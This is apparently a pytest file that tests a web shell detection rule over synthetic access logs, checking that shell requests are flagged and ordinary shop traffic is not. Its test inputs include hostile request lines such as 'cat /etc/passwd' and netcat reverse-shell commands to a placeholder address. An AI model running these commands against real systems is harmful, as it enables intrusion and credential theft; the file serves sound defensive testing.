"""The web shell rule (ml/webshell.py): what it must catch, and the ordinary traffic it must leave alone."""

import pandas as pd
import pytest

from ml.webshell import web_shell_rows

ATTACKER, SHOP = "203.0.113.9", "192.0.2.1"


def _request(ip, method, path, status, size=900, body=""):
    return {"ip": ip, "method": method, "path": path, "status": status, "size": size, "body": body}


def _log(*requests):
    d = pd.DataFrame([_request(*r) for r in requests])
    d["timestamp"] = pd.date_range("2026-12-01", periods=len(d), freq="7s", tz="UTC").astype(str)
    return d


def _hits(*requests):
    return int(web_shell_rows(_log(*requests)).sum())


@pytest.mark.parametrize(
    "path",
    [
        "/uploads/img_0142.php?c=id",
        "/uploads/a.phtml?x=whoami",
        "/wp-content/uploads/2026/12/logo.php?cmd=uname+-a",
        "/files/uploads/x.jsp?cmd=ls%20-la%20/var/www",
        "/tmp/s.php?id",
        "/uploads/photo.php.jpg?cmd=cat+/etc/passwd",
        "/uploads/upload.php?cmd=id",
        "/assets/style.php?cmd=whoami",
        "/static/evil.php?cmd=netcat%20-e%20/bin/bash%20192.0.2.7%204444",
        "/static/evil.php?cmd=nc.traditional+-e+/bin/sh+192.0.2.7+4444",
        "/images/c99.php",
    ],
)
def test_one_request_to_a_working_shell_is_enough(path):
    assert _hits((SHOP, "GET", "/", 200, 5120), (ATTACKER, "GET", path, 200, 54)) == 1
    assert _hits((SHOP, "GET", "/", 200, 5120), (ATTACKER, "GET", path, 404, 54)) == 0  # it was not there


def test_a_quiet_shell_is_found_without_any_command():
    post = (ATTACKER, "POST", "/uploads/img_0142.php", 200, 310)
    assert _hits(post, post) == 2
    upload = (ATTACKER, "POST", "/profile/avatar", 302, 0)
    look = (ATTACKER, "GET", "/uploads/img_0142.php", 200, 0)
    assert _hits(upload, look) == 1  # opened right after an upload by the same address
    assert _hits(look) == 0  # nothing points at a shell yet
    # once it is known, every request that reached it counts, also from another address
    assert _hits(look, ("198.51.100.4", "GET", "/uploads/img_0142.php?c=id", 200, 54)) == 2


def test_the_command_can_be_in_the_body():
    assert _hits((ATTACKER, "POST", "/assets/style.php", 200, 54, "cmd=whoami")) == 1


@pytest.mark.parametrize(
    "path",
    [
        "/uploads/photo.jpg",
        "/uploads/report.pdf?c=id",
        "/upload/index.php?route=product/category&sort=id",
        "/upload/index.php?c=user&m=list",
        "/uploads/thumb.php?src=cat.jpg&w=200",
        "/uploads/download.php?file=type",
        "/index.php?cmd=list",
        "/index.php?c=find",
        "/search.php?q=cat+food",
        "/shop.php?run=ls",
        "/cgi-bin/webscr.cgi?cmd=_s-xclick",
        "/images/style.php?v=3",
    ],
)
def test_ordinary_pages_are_left_alone(path):
    visitors = [(f"192.0.2.{n}", "GET", path, 200, 700 + n) for n in range(2, 4)]
    assert _hits((SHOP, "GET", "/", 200, 5120), *visitors) == 0


def test_a_script_that_many_visitors_use_is_part_of_the_site():
    assert _hits(*[(f"192.0.2.{n}", "POST", "/uploads/send_photo.php", 200, 80) for n in range(1, 9)]) == 0


def test_a_site_that_answers_everything_with_its_front_page_has_no_shell():
    assert _hits((SHOP, "GET", "/", 200, 5120), (ATTACKER, "GET", "/uploads/c99.php?cmd=id", 200, 5120)) == 0


def test_missing_values_do_not_break_it():
    d = _log((ATTACKER, "GET", "/uploads/a.php?c=id", 200, 54), (ATTACKER, "GET", "/", 200, 10))
    d["size"] = d["size"].astype(float)
    d.loc[1, ["ip", "path", "body", "size"]] = None
    assert web_shell_rows(d).tolist() == [True, False]
    assert web_shell_rows(d.drop(columns=["size", "body"])).tolist() == [True, False]


def _sessions(monkeypatch, rule):
    """The attacker, a shopper and the number of marked requests, when the learned model says nothing."""
    import ml.context_model as cm
    from ml.defense import add_defense
    from ml.sessions import analyze_sessions
    from ml.stage import add_stages

    monkeypatch.setattr(cm, "predict_behaviours", lambda model, X: ([""] * len(X), None))
    shell = "/uploads/img_0142.php"
    d = _log(
        (SHOP, "GET", "/", 200, 5120),
        (ATTACKER, "POST", "/upload", 200, 300),
        (ATTACKER, "GET", shell, 200, 0),
        (ATTACKER, "GET", shell + "?c=id", 200, 54),
        (ATTACKER, "POST", shell, 200, 300),
        (SHOP, "GET", "/products", 200, 4100),
    )
    d["pred"], d["proba"] = 0, 0.01
    sessions, reqs = analyze_sessions(d, object(), web_shell_rule=rule)
    reqs, sessions = add_stages(reqs.assign(type_pred=""), sessions)
    by_ip = add_defense(reqs, sessions).set_index("ip")
    return by_ip.loc[ATTACKER], by_ip.loc[SHOP], int(reqs["session_attack"].sum())


def test_the_visitor_is_critical_blocked_and_gets_a_fix(monkeypatch):
    attacker, shopper, marked = _sessions(monkeypatch, True)
    assert attacker["behaviours"] == ["webshell"] and marked == 3
    assert (attacker["risk_level"], attacker["stage"], attacker["action"]) == ("critical", "exploitation", "block")
    assert attacker["fixes"][0]["matches"][0]["id"] == "web-shell"
    assert any("^/uploads/" in r for r in attacker["waf_rules"])
    assert (shopper["risk_score"], shopper["action"]) == (0, "allow")


def test_off_by_default_so_the_sealed_tests_stay_as_they_were(monkeypatch):
    attacker, _, marked = _sessions(monkeypatch, False)
    assert (attacker["risk_score"], marked) == (0, 0)


def test_the_word_netcat_alone_is_not_enough_outside_an_upload_folder():
    home = (SHOP, "GET", "/", 200, 5120)
    assert _hits(home, (ATTACKER, "GET", "/tools/run.php?cmd=netcat", 200, 54)) == 0
    assert _hits(home, (ATTACKER, "GET", "/search.php?q=netcat+-e+/bin/bash", 200, 54)) == 0
